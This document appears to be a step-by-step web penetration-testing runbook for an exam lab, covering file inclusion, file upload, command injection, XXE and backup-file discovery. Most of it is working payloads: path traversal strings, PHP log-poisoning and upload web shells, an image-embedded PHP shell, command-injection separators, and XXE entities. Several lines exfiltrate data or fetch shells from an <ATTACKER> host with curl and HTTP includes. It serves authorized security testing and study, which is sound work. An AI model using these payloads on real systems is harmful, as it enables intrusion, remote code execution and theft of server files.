# Phase 4 — File & Resource Attacks: Sequential Runbook

**Format 1 of 3 — linear script.** Read top to bottom, do each step in order, in one pass per target. No tables to branch through — if a step doesn't apply, skip to the next one. Scope per `ine-to-wstg.md`: `WSTG-ATHZ-01` (directory traversal/file inclusion), `WSTG-INPV-07` (XML injection/XXE), `WSTG-INPV-11` (code injection), `WSTG-INPV-12` (OS command injection), `WSTG-CONF-03` (file extension handling), `WSTG-CONF-04` (backup/unreferenced files), `WSTG-CONF-09` (file permission), `WSTG-BUSL-08`/`WSTG-BUSL-09` (file upload). `WSTG-CONF-11` (subdomain takeover) is also listed against this folder but belongs to recon — skip it here.

Authorized targets only. Read the question before testing — it tells you which step to start on and what counts as "done."

---

### Step 1 — List every candidate

Pull from Phase 1: every parameter that names a file/path, every upload form, every import/export feature, and any endpoint that accepts XML, SOAP, SVG, or an office document. Send each one's normal request to Burp Repeater and keep a clean copy.

```bash
mkdir -p recon && mousepad recon/req.txt &
```

### Step 2 — Fire a traversal payload at every file/path parameter

```text
../../../etc/passwd
..\..\..\windows\win.ini
```

A real file's content in the response confirms it. If nothing happens, retry once with an encoded variant before moving on:

```text
%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd         single URL-encode
%252e%252e%252f...                               double URL-encode (filter decodes once, you decode twice)
....//....//....//etc/passwd                     non-recursive strip bypass
../../../etc/passwd%00.jpg                       null byte, legacy PHP only
```

No parameter confirms? Go to Step 6.

### Step 3 — Name the OS and the backend

Whichever payload in Step 2 rendered tells you the OS. Phase 1's headers/whatweb output tell you the backend language. Write both down — every remaining step in this block depends on them.

### Step 4 — If PHP: read source first, then escalate to execution

```text
<PARAM>=php://filter/convert.base64-encode/resource=<FILE>
```
Decode with `base64 -d`. This alone answers any "what's in this file" question — stop here if that's all that's asked.

For execution, poison something the server logs or stores, then include it:

```text
User-Agent: <?php system($_GET['cmd']); ?>
<PARAM>=../../../../../../var/log/apache2/access.log&cmd=id
```

If that log path 404s, try the session file instead (set any session value to the same payload first):

```text
<PARAM>=../../../../../../var/lib/php/sessions/sess_<PHPSESSID>&cmd=id
```

Only if both fail, and the stack looks old/misconfigured, try a remote wrapper (needs `allow_url_include=On`, off by default since PHP 5.2):

```text
<PARAM>=php://input                (POST body executes)
<PARAM>=http://<ATTACKER>/shell.txt
```

### Step 5 — If not PHP, or escalation fails: stop here on this parameter

Note the read-only finding and move to the next candidate. Don't force a wrapper that doesn't apply — go to Step 6.

### Step 6 — Test every upload form

1. Upload a real file. Find where it's stored, request it directly.
2. If it renders as static (not executed), the directory blocks execution — note that fact, you'll need it in Step 7.
3. If it already executes, upload a minimal shell and confirm with `?cmd=id`. Done with this form.

### Step 7 — If the upload didn't execute: bypass, cheapest first

```text
Content-Type: application/x-php  →  image/jpeg
shell.php.jpg / shell.pHp / shell.phtml / shell.php5 / shell.phar
```

Still blocked? Try escaping the directory via the filename, or overriding execution with `.htaccess` (Apache only):

```text
filename="../../../../var/www/html/shell.php"
```
```apacheconf
AddType application/x-httpd-php .jpg
```

Still blocked? Content inspection is active — hide the payload in valid file bytes:

```bash
exiftool -Comment='<?php system($_GET["cmd"]); ?>' image.jpg
```

Confirm with real command output, not a `200`.

### Step 8 — Test every feature that visibly shells out

```text
; id | id || id && id `id` $(id)
```

Output renders → done, read the answer. Nothing renders → confirm blind with timing:

```text
; ping -c 10 127.0.0.1    Linux
& ping -n 10 127.0.0.1    Windows
```

Timing confirms but you need a value, not just yes/no → redirect output somewhere reachable, or exfiltrate to a listener on your own subnet (Kali has no internet on exam day):

```text
; whoami > /var/www/static/out.txt
; curl http://<ATTACKER>/$(whoami)
```

If the feature is an `eval`-style sink instead of a shell call, use a language payload instead of a separator: `;phpinfo();` (PHP), `__import__('os').system('id')` (Python).

### Step 9 — Test every XML/SOAP/SVG/document-consuming endpoint

```xml
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<data>&xxe;</data>
```

Value reflects or an error names the file → read it, done. Need internal network access instead → swap the `SYSTEM` target for an internal URL. Nothing reflects at all → host a DTD on a listener on your own subnet and chain a parameter entity:

```xml
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://<ATTACKER>/?x=%file;'>">
%eval; %exfil;
```

No raw XML body reachable, only an SVG/DOCX upload → embed the same entities there instead.

### Step 10 — Enumerate backups and extensions, no injection needed

```bash
ffuf -u "http://<VHOST>/FUZZ" -w /usr/share/seclists/Discovery/Web-Content/raft-small-extensions.txt -mc 200
```

Also check by hand: `.git/`, `.env`, `config.php.bak`, `web.config.bak`, `wp-config.php~`. Anything found, read it directly or through Step 2/4 if it's outside the web root. Confirm which extensions actually execute while you're here — reuse that fact in Step 7.

### Step 11 — Automate what's confirmed

```bash
commix -r recon/req.txt -p "<PARAM>" --batch
```

One instance at a time, only on a parameter already confirmed in Step 8.

### Step 12 — Close out

- Check: did every file/path parameter get Step 2? Every upload form Step 6? Every shelling feature Step 8? Every XML endpoint Step 9?
- Check: is a found file/directory world-readable or writable beyond intent (`WSTG-CONF-09`)? Note it as impact, not a separate finding.
- If a `phar://` wrapper or a serialized blob turns up, that's deserialization — test it only then, not before.
- Record each answer with its payload and evidence. Copy everything to the host PC before a Kali reset.

---

**If something doesn't work:** re-check the OS/backend you wrote down in Step 3 before trying a different payload — most dead ends in this phase are a payload built for the wrong OS or the wrong backend, not a genuinely unexploitable target.
